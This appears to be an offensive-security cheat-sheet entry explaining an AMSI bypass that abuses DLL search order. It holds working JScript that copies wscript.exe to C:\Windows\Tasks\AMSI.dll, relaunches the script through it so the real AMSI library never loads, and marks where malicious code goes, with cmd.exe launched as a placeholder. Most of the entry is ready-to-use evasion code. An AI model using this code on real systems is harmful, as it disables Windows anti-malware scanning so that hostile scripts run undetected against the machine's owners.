# Abuse DLL Search Order

## Rename wscript.exe to amsi.dll

* Instead of trying to hijack the DLL loading
* If a process named "amsi.dll" tries to load a DLL of the same name, LoadLibraryExW will report it's already in memory and abort to load to improve efficiency
* In this Amsi Bypass, it copies C:\Windows\System32\wscript.exe binary to a different location and rename it to AMSI.dll in order to prevent loading the real AMSI.dll

```javascript
var filesys = new ActiveXObject("Scripting.FileSystemObject");
var sh = new ActiveXObject('WScript.Shell');
try
{
    if(filesys.FileExists("C:\\Windows\\Tasks\\AMSI.dll")==0)
    {
        throw new Error(1, '');
    }
}
catch(e)
{
    filesys.CopyFile("C:\\Windows\\System32\\wscript.exe", "C:\\Windows\\Tasks\\AMSI.dll");
    sh.Exec("C:\\Windows\\Tasks\\AMSI.dll -e:{F414C262-6AC0-11CF-B6D1-00AA00BBBB58} "+WScript.ScriptFullName);
    WScript.Quit(1);
}

// Add malicious code below
sh.Run("cmd.exe")
```
